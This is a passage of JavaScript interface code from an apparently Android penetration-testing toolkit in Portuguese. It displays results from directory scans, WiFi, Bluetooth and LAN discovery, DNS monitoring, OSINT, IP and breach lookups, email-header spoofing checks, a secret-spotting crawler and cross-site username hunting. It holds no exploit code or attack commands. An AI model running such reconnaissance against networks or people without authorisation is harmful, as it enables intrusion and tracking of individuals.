  } else html += '<div class="msg info">Nenhum subdomínio resolvido.</div>';
  out.innerHTML = html;
}

// ============================================================ Directory Scan
async function runDirscan() {
  const out = document.getElementById("dir-out");
  const url = document.getElementById("dir-url").value.trim();
  if (!url) return error(out, "Informe uma URL.");
  loading(out);
  const r = await nativeCall("dirscan", { url });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Directory Scan", d.base, d);
  let html = `<div class="card"><div class="kv"><b>Base:</b> ${escapeHtml(d.base)}<br><b>Testados:</b> ${d.tested}<br><b>Achados:</b> ${d.found.length}</div></div>`;
  if (d.found.length) {
    html += "<table><thead><tr><th>Status</th><th>Caminho</th><th>Tam.</th></tr></thead><tbody>";
    for (const f of d.found) {
      const cls = f.status < 300 ? "ok" : f.status < 400 ? "warn" : "bad";
      html += `<tr><td><span class="badge ${cls}">${f.status}</span></td><td><a class="mini" href="${f.url}" target="_blank" rel="noopener">${escapeHtml(f.path)}</a></td><td>${f.size} B</td></tr>`;
    }
    html += "</tbody></table>";
  } else html += '<div class="msg info">Nenhum caminho interessante encontrado.</div>';
  out.innerHTML = html;
}

// ============================================================ WiFi Recon
const RISK_LABEL = {
  critico: { cls: "bad", txt: "CRÍTICO" },
  alto: { cls: "bad", txt: "ALTO" },
  medio: { cls: "warn", txt: "MÉDIO" },
  baixo: { cls: "ok", txt: "OK" },
  otimo: { cls: "ok", txt: "ÓTIMO" },
};
async function runWifi() {
  const out = document.getElementById("wifi-out");
  loading(out);
  const r = await nativeCall("wifiscan", {});
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  if (!d.networks.length) {
    return out.innerHTML = '<div class="msg info">Nenhuma rede encontrada. Verifique se o WiFi e a localização (GPS) estão ligados e tente novamente.</div>';
  }
  let html = `<div class="card"><div class="kv"><b>Redes:</b> ${d.count} &nbsp; <b>Abertas:</b> ${d.open} &nbsp; <b>Fracas:</b> ${d.weak}</div></div>`;
  for (const n of d.networks) {
    const rl = RISK_LABEL[n.risk] || { cls: "warn", txt: n.risk };
    html += `<div class="card">
      <div class="kv" style="display:flex;justify-content:space-between;align-items:center">
        <b style="color:var(--text);font-size:15px">${escapeHtml(n.ssid)}</b>
        <span class="badge ${rl.cls}">${rl.txt}</span>
      </div>
      <div class="kv"><b>BSSID:</b> ${escapeHtml(n.bssid)}${n.vendor !== "—" ? " (" + escapeHtml(n.vendor) + ")" : ""}</div>
      <div class="kv"><b>Segurança:</b> ${escapeHtml(n.security)}${n.wps ? ' <span class="badge warn">WPS</span>' : ""}</div>
      <div class="kv"><b>Sinal:</b> ${n.rssi} dBm (${n.quality}%) &nbsp; <b>Canal:</b> ${n.channel} &nbsp; <b>Banda:</b> ${escapeHtml(n.band)}</div>
    </div>`;
  }
  out.innerHTML = html;
}

// ============================================================ Bluetooth Recon
async function runBle() {
  const out = document.getElementById("ble-out");
  const seconds = parseInt(document.getElementById("ble-seconds").value) || 8;
  loading(out);
  const r = await nativeCall("blescan", { seconds });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Bluetooth Recon", `${d.count} dispositivos`, d);
  if (!d.devices.length) return out.innerHTML = '<div class="msg info">Nenhum dispositivo BLE anunciando por perto.</div>';
  let html = `<div class="card"><div class="kv"><b>Dispositivos:</b> ${d.count}</div></div>`;
  for (const dev of d.devices) {
    html += `<div class="card">
      <div class="kv" style="display:flex;justify-content:space-between;align-items:center">
        <b style="color:var(--text)">${escapeHtml(dev.name)}</b>
        <span class="badge ${dev.rssi > -70 ? "ok" : "warn"}">${dev.rssi} dBm</span>
      </div>
      <div class="kv copyable" onclick='copy(${JSON.stringify(dev.address)})'><b>Endereço:</b> ${escapeHtml(dev.address)}</div>
      <div class="kv">${dev.connectable ? '<span class="badge">conectável</span>' : '<span class="badge">não-conectável</span>'}</div>
    </div>`;
  }
  out.innerHTML = html;
}

// ============================================================ Monitor de Tráfego (VPN/DNS)
async function runVpnStart() {
  const out = document.getElementById("vpn-out");
  loading(out);
  const r = await nativeCall("vpnstart", {});
  if (!r.ok) return error(out, r.error);
  out.innerHTML = '<div class="msg info">Monitor iniciado. Use "Atualizar lista" para ver as consultas DNS observadas.</div>';
}
async function runVpnStop() {
  const out = document.getElementById("vpn-out");
  await nativeCall("vpnstop", {});
  out.innerHTML = '<div class="msg info">Monitor parado.</div>';
}
async function runVpnRefresh() {
  const out = document.getElementById("vpn-out");
  loading(out);
  const r = await nativeCall("vpnlog", {});
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  let html = `<div class="card"><div class="kv"><span class="badge ${d.running ? "ok" : "warn"}">${d.running ? "monitor ativo" : "monitor parado"}</span></div></div>`;
  if (!d.log.length) return out.innerHTML = html + '<div class="msg info">Nenhuma consulta DNS registrada ainda.</div>';
  html += "<table><thead><tr><th>Hora</th><th>App</th><th>Domínio</th><th>Tipo</th><th>Status</th><th>Resolvido para</th></tr></thead><tbody>";
  for (const e of d.log) {
    const rcodeCls = e.rcode === "NOERROR" ? "ok" : (e.rcode === "TIMEOUT" ? "warn" : "bad");
    const answers = (e.answers || []).map(a => escapeHtml(a)).join(", ");
    html += `<tr><td>${escapeHtml(e.time)}</td><td>${escapeHtml(e.app || "?")}</td><td>${escapeHtml(e.domain)}</td><td>${escapeHtml(e.type)}</td><td><span class="badge ${rcodeCls}">${escapeHtml(e.rcode || "?")}</span></td><td>${answers}</td></tr>`;
  }
  html += "</tbody></table>";
  out.innerHTML = html;
}

// ============================================================ CVE Search (NVD)
const SEV_CLS = { CRITICAL: "bad", HIGH: "bad", MEDIUM: "warn", LOW: "ok", NONE: "ok" };
async function runCve() {
  const out = document.getElementById("cve-out");
  const q = document.getElementById("cve-q").value.trim();
  if (!q) return error(out, "Informe um termo, produto, protocolo ou CVE-ID.");
  loading(out);
  const r = await nativeCall("cvesearch", { query: q, exact: document.getElementById("cve-exact").checked });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("CVE Search", q, d);
  if (!d.results.length) return out.innerHTML = `<div class="msg info">Nada encontrado para "${escapeHtml(d.query)}".</div>`;
  let html = `<div class="msg info">Mostrando ${d.shown} de ${d.total} resultado(s) — ordenado por severidade.</div>`;
  for (const c of d.results) {
    const sev = (c.severity || "—").toUpperCase();
    const cls = SEV_CLS[sev] || "warn";
    const score = c.score >= 0 ? c.score.toFixed(1) : "—";
    html += `<div class="card">
      <div class="kv" style="display:flex;justify-content:space-between;align-items:center;gap:8px">
        <b style="color:var(--text);font-size:15px">${escapeHtml(c.id)}</b>
        <span class="badge ${cls}">${escapeHtml(sev)} ${score}</span>
      </div>
      <div class="kv" style="color:var(--muted)">Publicado: ${escapeHtml(c.published || "—")}</div>
      <div class="kv" style="font-family:inherit;line-height:1.5">${escapeHtml(c.description)}</div>
      <div class="actions" style="display:flex;gap:8px;margin-top:8px">
        <span class="mini" onclick='copy(${JSON.stringify(c.id)})'>Copiar ID</span>
        <a class="mini" href="${c.url}" target="_blank" rel="noopener">NVD &#8599;</a>
      </div>
    </div>`;
  }
  out.innerHTML = html;
}

// ============================================================ Coleta OSINT passiva
function listCard(title, items, opts) {
  opts = opts || {};
  if (!items || !items.length) return `<div class="card"><h4>${escapeHtml(title)} (0)</h4><div class="kv" style="color:var(--muted)">nada</div></div>`;
  let html = `<div class="card"><h4>${escapeHtml(title)} (${items.length})</h4>`;
  for (const it of items) {
    if (opts.link) html += `<div class="kv"><a class="mini" href="${it}" target="_blank" rel="noopener" style="display:inline-block">${escapeHtml(it)}</a></div>`;
    else html += `<div class="kv copyable" onclick='copy(${JSON.stringify(it)})'>${escapeHtml(it)}</div>`;
  }
  return html + "</div>";
}
async function runOsint() {
  const out = document.getElementById("osint-out");
  const domain = document.getElementById("osint-domain").value.trim();
  if (!domain) return error(out, "Informe um domínio.");
  loading(out);
  const r = await nativeCall("osint", { domain });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("OSINT", domain, d);
  let html = "";
  const ip = d.ip_info || {};
  if (ip.ip) {
    html += `<div class="card"><h4>IP / Infraestrutura</h4>
      <div class="kv"><b>IP:</b> ${escapeHtml(ip.ip)}</div>
      ${ip.reverse ? `<div class="kv"><b>rDNS:</b> ${escapeHtml(ip.reverse)}</div>` : ""}
      ${ip.org ? `<div class="kv"><b>Org:</b> ${escapeHtml(ip.org)}</div>` : ""}
      ${ip.isp ? `<div class="kv"><b>ISP:</b> ${escapeHtml(ip.isp)}</div>` : ""}
      ${ip.asn ? `<div class="kv"><b>ASN:</b> ${escapeHtml(ip.asn)}</div>` : ""}
      ${ip.city || ip.country ? `<div class="kv"><b>Local:</b> ${escapeHtml([ip.city, ip.country].filter(Boolean).join(", "))}</div>` : ""}
    </div>`;
  }
  html += listCard("Subdomínios (crt.sh)", d.subdomains);
  html += listCard("URLs históricas (Wayback)", d.wayback, { link: true });
  out.innerHTML = html;
}

async function runWellknown() {
  const out = document.getElementById("osint-out");
  const domain = document.getElementById("osint-domain").value.trim();
  if (!domain) return error(out, "Informe um domínio.");
  loading(out);
  const r = await nativeCall("wellknown", { domain });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("security.txt/Sitemap", domain, d);
  let html = "";
  const sec = d.security_txt || {};
  const secKeys = Object.keys(sec);
  html += `<div class="card"><h4>security.txt</h4>${secKeys.length
    ? secKeys.map(k => `<div class="kv"><b>${escapeHtml(k)}:</b> ${escapeHtml(sec[k])}</div>`).join("")
    : '<div class="kv"><span class="badge">não encontrado</span></div>'}</div>`;
  html += listCard("robots.txt — Disallow", d.robots_disallow);
  html += listCard("Sitemap — URLs", d.sitemap_urls, { link: true });
  out.innerHTML = html;
}

// ============================================================ IP Info (multi-fonte)
async function runIpinfo() {
  const out = document.getElementById("ipinfo-out");
  const ipRaw = document.getElementById("ipinfo-ip").value.trim();
  if (!ipRaw) return error(out, "Informe um IP ou domínio.");
  loading(out);
  const r = await nativeCall("ipinfo", { ip: ipRaw });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("IP Info", d.ip || d.input, d);
  const h = d.hosting || {};
  let html = `<div class="card">
    <h4>Resumo</h4>
    <div class="kv"><b>IP:</b> ${escapeHtml(d.ip)}</div>
    <div class="kv"><b>Datacenter / VPS / cloud provável:</b> <span class="badge ${h.likely_datacenter ? "bad" : "ok"}">${h.likely_datacenter ? "SIM" : "não detectado"}</span></div>
    ${h.provider_guess ? `<div class="kv"><b>Provedor provável:</b> ${escapeHtml(h.provider_guess)}</div>` : ""}
    ${h.proxy_or_vpn ? `<div class="kv"><span class="badge warn">Proxy/VPN sinalizado por alguma fonte</span></div>` : ""}
    ${h.tor_exit ? `<div class="kv"><span class="badge bad">Nó Tor conhecido (onionoo)</span></div>` : ""}
    ${d.divergent_location ? `<div class="kv"><span class="badge warn">&#9888; As fontes divergem quanto à localização (normal, cada uma usa base própria)</span></div>` : ""}
    ${(h.reasons || []).map(rs => `<div class="kv" style="color:var(--muted)">&bull; ${escapeHtml(rs)}</div>`).join("")}
  </div>`;

  if (!d.sources || !d.sources.length) {
    out.innerHTML = html + '<div class="msg info">Nenhuma das fontes respondeu (sem internet ou IP inválido?).</div>';
    return;
  }
  for (const s of d.sources) {
    html += `<div class="card">
      <div class="kv"><b style="color:var(--text)">${escapeHtml(s.source)}</b></div>
      ${(s.city || s.region || s.country) ? `<div class="kv"><b>Local:</b> ${escapeHtml([s.city, s.region, s.country].filter(Boolean).join(", "))}</div>` : ""}
      ${s.isp ? `<div class="kv"><b>ISP:</b> ${escapeHtml(s.isp)}</div>` : ""}
      ${s.org ? `<div class="kv"><b>Org:</b> ${escapeHtml(s.org)}</div>` : ""}
      ${s.asn ? `<div class="kv"><b>ASN:</b> ${escapeHtml(s.asn)}</div>` : ""}
      ${s.reverse ? `<div class="kv"><b>rDNS:</b> ${escapeHtml(s.reverse)}</div>` : ""}
    </div>`;
  }
  out.innerHTML = html;
}

// ============================================================ RDAP / ASN
async function runRdap() {
  const out = document.getElementById("rdap-out");
  const q = document.getElementById("rdap-q").value.trim();
  if (!q) return error(out, "Informe um IP, domínio ou ASN.");
  loading(out);
  const r = await nativeCall("rdap", { query: q });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("RDAP/ASN", d.ip || ("AS" + d.asn) || d.query, d);
  let html = `<div class="card"><h4>Registro</h4>
    ${d.ip ? `<div class="kv"><b>IP:</b> ${escapeHtml(d.ip)}</div>` : ""}
    ${d.asn ? `<div class="kv"><b>ASN:</b> AS${d.asn}</div>` : ""}
    ${d.name ? `<div class="kv"><b>Nome:</b> ${escapeHtml(d.name)}</div>` : ""}
    ${d.description ? `<div class="kv"><b>Descrição:</b> ${escapeHtml(d.description)}</div>` : ""}
    ${d.country ? `<div class="kv"><b>País:</b> ${escapeHtml(d.country)}</div>` : ""}
    ${d.rir ? `<div class="kv"><b>RIR:</b> ${escapeHtml(d.rir)}</div>` : ""}
    ${d.allocated ? `<div class="kv"><b>Alocado em:</b> ${escapeHtml(d.allocated)}</div>` : ""}
  </div>`;
  if (d.prefixes && d.prefixes.length) {
    html += `<div class="card"><h4>Blocos de IP (${d.prefixes.length})</h4>`;
    for (const pre of d.prefixes) {
      html += `<div class="kv copyable" onclick='copy(${JSON.stringify(pre.prefix)})'>
        <b>${escapeHtml(pre.prefix)}</b> ${pre.country ? `<span class="badge">${escapeHtml(pre.country)}</span>` : ""}
        ${pre.name || pre.description ? `<br><span style="color:var(--muted);font-size:12px">${escapeHtml(pre.name || pre.description)}</span>` : ""}
      </div>`;
    }
    html += "</div>";
  } else {
    html += '<div class="msg info">Nenhum bloco de IP retornado.</div>';
  }
  out.innerHTML = html;
}

// ============================================================ Vazamentos (HIBP)
async function runBreach() {
  const out = document.getElementById("breach-out");
  const email = document.getElementById("breach-email").value.trim();
  const apiKey = document.getElementById("breach-key").value.trim();
  if (!email) return error(out, "Informe um e-mail.");
  loading(out);
  const r = await nativeCall("breach", { email, apiKey });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Vazamentos (HIBP)", email, { email: d.email, found: d.found, count: (d.breaches || []).length });
  if (!d.found) return out.innerHTML = `<div class="msg info">&#9989; Nenhum vazamento conhecido para ${escapeHtml(email)}.</div>`;
  let html = `<div class="msg info"><span class="badge bad">${d.breaches.length}</span> vazamento(s) encontrado(s) para ${escapeHtml(email)}:</div>`;
  for (const b of d.breaches) {
    html += `<div class="card">
      <div class="kv"><b style="color:var(--text)">${escapeHtml(b.name)}</b> <span style="color:var(--muted)">(${escapeHtml(b.date)})</span></div>
      <div class="kv">${escapeHtml(b.description).slice(0, 300)}</div>
      <div class="kv"><b>Dados expostos:</b> ${(b.classes || []).map(c => `<span class="badge warn">${escapeHtml(c)}</span>`).join(" ")}</div>
    </div>`;
  }
  out.innerHTML = html;
}

// ============================================================ Análise de Cabeçalho de E-mail (100% local)
function mhIsPrivateIp(ip) {
  if (!ip) return false;
  if (ip.includes(":")) {
    const l = ip.toLowerCase();
    return l === "::1" || l.startsWith("fe80:") || l.startsWith("fc") || l.startsWith("fd");
  }
  const m = ip.match(/^(\d{1,3})\.(\d{1,3})\.\d{1,3}\.\d{1,3}$/);
  if (!m) return false;
  const a = +m[1], b = +m[2];
  return a === 10 || a === 127 || a === 0 || (a === 172 && b >= 16 && b <= 31) || (a === 192 && b === 168) || (a === 169 && b === 254);
}
function mhExtractIps(s) {
  const out = [];
  // IPs entre colchetes (formato padrão do Received: "host [1.2.3.4]" ou "[2001:db8::1]")
  for (const b of (s.match(/\[([0-9a-fA-F]*(?:[.:][0-9a-fA-F]*)+)\]/g) || [])) out.push(b.slice(1, -1));
  out.push(...(s.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || []));
  // IPv6 solto: só aceita se tiver letra hex ou "::" (evita confundir com horários HH:MM:SS)
  for (const c of (s.match(/\b(?:[0-9a-fA-F]{1,4}:){2,7}[0-9a-fA-F]{1,4}\b/g) || [])) {
    if (/[a-fA-F]/.test(c) || c.includes("::")) out.push(c);
  }
  return [...new Set(out)];
}
function mhExtractEmail(s) {
  if (!s) return "";
  const m = s.match(/<([^>]+)>/) || s.match(/([\w.+-]+@[\w.-]+)/);
  return m ? m[1].trim() : "";
}
function mhDomain(addr) {
  const i = (addr || "").lastIndexOf("@");
  return i >= 0 ? addr.slice(i + 1).toLowerCase() : "";
}
function mhAuthBadge(word) {
  const w = (word || "").toLowerCase();
  if (w === "pass") return "ok";
  if (w === "fail" || w === "hardfail") return "bad";
  return "warn"; // softfail, neutral, none, temperror, permerror...
}
function mhParseHeader(raw) {
  const headerPart = raw.split(/\r?\n\r?\n/)[0];
  const lines = [];
  for (const l of headerPart.split(/\r?\n/)) {
    if (/^[ \t]/.test(l) && lines.length) lines[lines.length - 1] += " " + l.trim();
    else if (l.trim()) lines.push(l);
  }
  const fields = {};
  for (const l of lines) {
    const idx = l.indexOf(":");
    if (idx < 0) continue;
    const name = l.slice(0, idx).trim().toLowerCase();
    const value = l.slice(idx + 1).trim();
    (fields[name] = fields[name] || []).push(value);
  }
  const get1 = n => (fields[n] && fields[n][0]) || "";

  const received = (fields["received"] || []).map(v => ({
    raw: v,
    from: (v.match(/from\s+([^\s;]+(?:\s*\([^)]*\))?)/i) || [])[1] || "",
    by: (v.match(/\bby\s+([^\s;]+)/i) || [])[1] || "",
    ips: mhExtractIps(v),
    ts: v.split(";").slice(-1)[0].trim(),
  }));
  const chain = received.slice().reverse(); // ordem cronológica: origem primeiro
  let originHop = null, originIp = "";
  for (const hop of chain) {
    const pub = hop.ips.find(ip => !mhIsPrivateIp(ip));
    if (pub) { originHop = hop; originIp = pub; break; }
  }

  const authParsed = (fields["authentication-results"] || []).map(v => ({
    raw: v,
    spf: (v.match(/\bspf=(\w+)/i) || [])[1] || "",
    dkim: (v.match(/\bdkim=(\w+)/i) || [])[1] || "",
    dmarc: (v.match(/\bdmarc=(\w+)/i) || [])[1] || "",
  }));
  const receivedSpfResult = (get1("received-spf").match(/^(\w+)/) || [])[1] || "";

  const fromAddr = mhExtractEmail(get1("from"));
  const replyToAddr = mhExtractEmail(get1("reply-to"));
  const returnPathAddr = mhExtractEmail(get1("return-path"));
  const fromDomain = mhDomain(fromAddr);
  const replyToDomain = mhDomain(replyToAddr);
  const returnPathDomain = mhDomain(returnPathAddr);

  const findings = [];
  if (authParsed.length) {
    const last = authParsed[0];
    if (last.spf && mhAuthBadge(last.spf) !== "ok") findings.push({ sev: mhAuthBadge(last.spf), text: `SPF: ${last.spf.toUpperCase()}` });
    if (last.dkim && mhAuthBadge(last.dkim) !== "ok") findings.push({ sev: mhAuthBadge(last.dkim), text: `DKIM: ${last.dkim.toUpperCase()}` });
    if (last.dmarc && mhAuthBadge(last.dmarc) !== "ok") findings.push({ sev: mhAuthBadge(last.dmarc), text: `DMARC: ${last.dmarc.toUpperCase()}` });
  } else if (receivedSpfResult) {
    if (mhAuthBadge(receivedSpfResult) !== "ok") findings.push({ sev: mhAuthBadge(receivedSpfResult), text: `Received-SPF: ${receivedSpfResult.toUpperCase()}` });
  } else {
    findings.push({ sev: "warn", text: "Nenhum resultado de SPF/DKIM/DMARC encontrado no cabeçalho." });
  }
  if (returnPathDomain && fromDomain && returnPathDomain !== fromDomain) {
    findings.push({ sev: "bad", text: `From (${fromDomain}) e Return-Path (${returnPathDomain}) são domínios diferentes — sinal clássico de spoofing.` });
  }
  if (replyToDomain && fromDomain && replyToDomain !== fromDomain) {
    findings.push({ sev: "warn", text: `From (${fromDomain}) e Reply-To (${replyToDomain}) são domínios diferentes.` });
  }

  return {
    from: get1("from"), to: get1("to"), subject: get1("subject"), date: get1("date"),
    messageId: get1("message-id"), xMailer: get1("x-mailer") || get1("x-mimeole"),
    fromAddr, replyToAddr, returnPathAddr, fromDomain, replyToDomain, returnPathDomain,
    chain, originHop, originIp, authParsed, receivedSpfResult, findings,
  };
}
function mhCheckIp(ip) {
  selectTool("ipinfo");
  document.getElementById("ipinfo-ip").value = ip;
  runIpinfo();
}
function runMailHeader() {
  const out = document.getElementById("mh-out");
  const raw = document.getElementById("mh-raw").value;
  if (!raw.trim()) return error(out, "Cole o cabeçalho do e-mail primeiro.");
  let d;
  try { d = mhParseHeader(raw); } catch (e) { return error(out, "Não consegui interpretar esse texto como cabeçalho de e-mail."); }
  addFinding("Análise de E-mail", d.fromAddr || d.originIp || "—", {
    from: d.fromAddr, returnPath: d.returnPathAddr, originIp: d.originIp,
    findings: d.findings.map(f => f.text),
  });

  let html = `<div class="card"><h4>Resumo</h4>
    ${d.from ? `<div class="kv"><b>De:</b> ${escapeHtml(d.from)}</div>` : ""}
    ${d.to ? `<div class="kv"><b>Para:</b> ${escapeHtml(d.to)}</div>` : ""}
    ${d.subject ? `<div class="kv"><b>Assunto:</b> ${escapeHtml(d.subject)}</div>` : ""}
    ${d.date ? `<div class="kv"><b>Data:</b> ${escapeHtml(d.date)}</div>` : ""}
    ${d.messageId ? `<div class="kv"><b>Message-ID:</b> ${escapeHtml(d.messageId)}</div>` : ""}
    ${d.xMailer ? `<div class="kv"><b>X-Mailer:</b> ${escapeHtml(d.xMailer)}</div>` : ""}
  </div>`;

  html += `<div class="card"><h4>Remetente — divergências</h4>
    <div class="kv"><b>From:</b> ${escapeHtml(d.fromAddr || "—")} ${d.fromDomain ? `<span class="badge">${escapeHtml(d.fromDomain)}</span>` : ""}</div>
    <div class="kv"><b>Reply-To:</b> ${escapeHtml(d.replyToAddr || "— (ausente)")} ${d.replyToDomain ? `<span class="badge ${d.replyToDomain === d.fromDomain ? "ok" : "warn"}">${escapeHtml(d.replyToDomain)}</span>` : ""}</div>
    <div class="kv"><b>Return-Path:</b> ${escapeHtml(d.returnPathAddr || "— (ausente)")} ${d.returnPathDomain ? `<span class="badge ${d.returnPathDomain === d.fromDomain ? "ok" : "bad"}">${escapeHtml(d.returnPathDomain)}</span>` : ""}</div>
  </div>`;

  html += `<div class="card"><h4>Autenticação</h4>`;
  if (d.authParsed.length) {
    for (const a of d.authParsed) {
      html += `<div class="kv">
        ${a.spf ? `<span class="badge ${mhAuthBadge(a.spf)}">SPF ${escapeHtml(a.spf)}</span> ` : ""}
        ${a.dkim ? `<span class="badge ${mhAuthBadge(a.dkim)}">DKIM ${escapeHtml(a.dkim)}</span> ` : ""}
        ${a.dmarc ? `<span class="badge ${mhAuthBadge(a.dmarc)}">DMARC ${escapeHtml(a.dmarc)}</span>` : ""}
      </div>`;
    }
  } else if (d.receivedSpfResult) {
    html += `<div class="kv"><span class="badge ${mhAuthBadge(d.receivedSpfResult)}">Received-SPF ${escapeHtml(d.receivedSpfResult)}</span></div>`;
  } else {
    html += `<div class="kv" style="color:var(--muted)">Nenhum Authentication-Results/Received-SPF encontrado.</div>`;
  }
  html += `</div>`;

  if (d.findings.length) {
    html += `<div class="card"><h4>Achados</h4>`;
    for (const f of d.findings) html += `<div class="kv"><span class="badge ${f.sev}">&#9888;</span> ${escapeHtml(f.text)}</div>`;
    html += `</div>`;
  }

  html += `<div class="card"><h4>Cadeia de servidores (Received) — origem &#8594; destino</h4>`;
  if (!d.chain.length) {
    html += `<div class="kv" style="color:var(--muted)">Nenhum cabeçalho "Received" encontrado.</div>`;
  } else {
    d.chain.forEach((hop, i) => {
      const isOrigin = hop === d.originHop;
      html += `<div class="kv" style="${isOrigin ? "border-left:3px solid var(--danger);padding-left:8px" : ""}">
        <b>#${i + 1}${isOrigin ? ' <span class="badge bad">origem provável</span>' : ""}</b><br>
        ${hop.from ? `de: ${escapeHtml(hop.from)}<br>` : ""}
        ${hop.by ? `por: ${escapeHtml(hop.by)}<br>` : ""}
        ${hop.ips.length ? `IPs: ${hop.ips.map(ip => `<span class="copyable" onclick='copy(${JSON.stringify(ip)})'>${escapeHtml(ip)}</span>`).join(", ")}<br>` : ""}
        ${hop.ts ? `<span style="color:var(--muted);font-size:12px">${escapeHtml(hop.ts)}</span>` : ""}
      </div>`;
    });
  }
  html += `</div>`;

  if (d.originIp) {
    html += `<div class="card"><div class="kv">
      <button class="run" onclick='mhCheckIp(${JSON.stringify(d.originIp)})'>Verificar ${escapeHtml(d.originIp)} no IP Info &#8594;</button>
    </div></div>`;
  }

  out.innerHTML = html;
}

// ============================================================ Crawler + JS
async function runCrawl() {
  const out = document.getElementById("crawl-out");
  const url = document.getElementById("crawl-url").value.trim();
  if (!url) return error(out, "Informe uma URL.");
  loading(out);
  const r = await nativeCall("crawl", { url });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Crawler", url, d);
  let html = "";
  if (d.secrets && d.secrets.length) {
    html += `<div class="card"><h4 style="color:var(--danger)">&#9888; Segredos possíveis (${d.secrets.length})</h4>`;
    for (const s of d.secrets) html += `<div class="kv"><span class="badge bad">${escapeHtml(s.type)}</span> <span class="copyable" onclick='copy(${JSON.stringify(s.match)})'>${escapeHtml(s.match)}</span><br><span style="color:var(--muted);font-size:11px">${escapeHtml(s.file)}</span></div>`;
    html += "</div>";
  }
  html += listCard("Endpoints em JS", d.endpoints);
  if (d.forms && d.forms.length) {
    html += `<div class="card"><h4>Formulários (${d.forms.length})</h4>`;
    for (const f of d.forms) html += `<div class="kv"><span class="badge warn">${escapeHtml(f.method)}</span> ${escapeHtml(f.action)}</div>`;
    html += "</div>";
  }
  html += listCard("E-mails", d.emails);
  html += listCard("Arquivos JS", d.js_files, { link: true });
  html += listCard("Links", d.links, { link: true });
  out.innerHTML = html;
}

// ============================================================ Rede Local
async function runLan() {
  const out = document.getElementById("lan-out");
  out.innerHTML = '<div class="msg info"><span class="spinner"></span>Varrendo a rede local (pode levar 1–2 min)...</div>';
  const r = await nativeCall("landiscover", {});
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Rede Local", d.subnet, d);
  const pub = d.public || {};
  let html = `<div class="card"><h4>Contexto</h4>
    <div class="kv"><b>IP local:</b> ${escapeHtml(d.local_ip)} &nbsp; <b>Sub-rede:</b> ${escapeHtml(d.subnet)}</div>
    ${pub.ip ? `<div class="kv"><b>IP público:</b> ${escapeHtml(pub.ip)}</div>` : ""}
    ${pub.org ? `<div class="kv"><b>Provedor:</b> ${escapeHtml(pub.org || pub.isp)}</div>` : ""}
    ${pub.city || pub.country ? `<div class="kv"><b>Local:</b> ${escapeHtml([pub.city, pub.country].filter(Boolean).join(", "))}</div>` : ""}
  </div>`;
  if (!d.hosts.length) {
    out.innerHTML = html + '<div class="msg info">Nenhum host respondeu na sub-rede.</div>';
    return;
  }
  html += `<div class="msg info">${d.count} host(s) vivo(s):</div>`;
  for (const h of d.hosts) {
    const ports = (h.ports || []).join(", ");
    html += `<div class="card">
      <div class="kv" style="display:flex;justify-content:space-between;align-items:center;gap:8px">
        <b style="color:var(--text)">${escapeHtml(h.ip)}</b>
        <span class="badge ok">${escapeHtml(h.guess)}</span>
      </div>
      ${h.hostname ? `<div class="kv"><b>Host:</b> ${escapeHtml(h.hostname)}</div>` : ""}
      <div class="kv"><b>Portas:</b> ${escapeHtml(ports)}</div>
      ${vectorsBlock(h.ports, false, h.ip)}
    </div>`;
  }
  out.innerHTML = html;
}

// ============================================================ Caça Username
async function runUserhunt() {
  const out = document.getElementById("uh-out");
  const user = document.getElementById("uh-user").value.trim();
  if (!user) return error(out, "Informe um username.");
  loading(out);
  const r = await nativeCall("username", { username: user });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Username", user, d);
  let html = `<div class="card"><div class="kv"><b>@${escapeHtml(d.username)}</b> — testados: ${d.tested}, encontrados: ${d.found.length}</div></div>`;
  if (d.found.length) {
    for (const f of d.found) html += `<div class="card"><div class="kv" style="display:flex;justify-content:space-between;align-items:center;gap:8px"><b>${escapeHtml(f.site)}</b><a class="mini" href="${f.url}" target="_blank" rel="noopener">Abrir &#8599;</a></div></div>`;
  } else html += '<div class="msg info">Não encontrado nas plataformas testadas.</div>';
  out.innerHTML = html;
}

// ============================================================ Relatório do projeto
let PROJECT = [];
try { PROJECT = JSON.parse(localStorage.getItem("pentoolkit_project") || "[]"); } catch (e) { PROJECT = []; }
function addFinding(module, target, data) {
  PROJECT.push({ module, target, ts: new Date().toISOString(), data });
  try { localStorage.setItem("pentoolkit_project", JSON.stringify(PROJECT)); } catch (e) {}
}
function clearReport() {
  if (!PROJECT.length) return toast("Já está vazio");
  PROJECT = [];
  try { localStorage.removeItem("pentoolkit_project"); } catch (e) {}
  renderReport();
  toast("Relatório limpo");
}
function renderReport() {
  const out = document.getElementById("report-out");
  if (!PROJECT.length) return out.innerHTML = '<div class="msg info">Nenhum resultado salvo ainda. Rode os módulos e eles aparecem aqui.</div>';
  let html = `<div class="msg info">${PROJECT.length} entrada(s) salvas.</div>`;
  for (let i = PROJECT.length - 1; i >= 0; i--) {
    const e = PROJECT[i];
    html += `<div class="card">
      <div class="kv" style="display:flex;justify-content:space-between;gap:8px">
        <b style="color:var(--accent)">${escapeHtml(e.module)}</b>
        <span style="color:var(--muted);font-size:11px">${escapeHtml(e.ts.replace("T", " ").slice(0, 19))}</span>
      </div>
      <div class="kv"><b>Alvo:</b> ${escapeHtml(e.target)}</div>
    </div>`;
  }
  out.innerHTML = html;
}
function buildHtmlReport() {
  const rows = PROJECT.map(e =>
    `<section><h2>${escapeHtml(e.module)} — ${escapeHtml(e.target)}</h2>
     <p class="ts">${escapeHtml(e.ts)}</p>
     <pre>${escapeHtml(JSON.stringify(e.data, null, 2))}</pre></section>`).join("\n");
  return `<!DOCTYPE html><html lang="pt-BR"><head><meta charset="UTF-8">
<title>PenToolkit — Relatório</title><style>
body{font-family:system-ui,sans-serif;max-width:900px;margin:20px auto;padding:0 16px;color:#111}
h1{border-bottom:2px solid #2f81f7}h2{color:#2f81f7;margin-top:28px}
.ts{color:#777;font-size:12px;margin:0 0 8px}
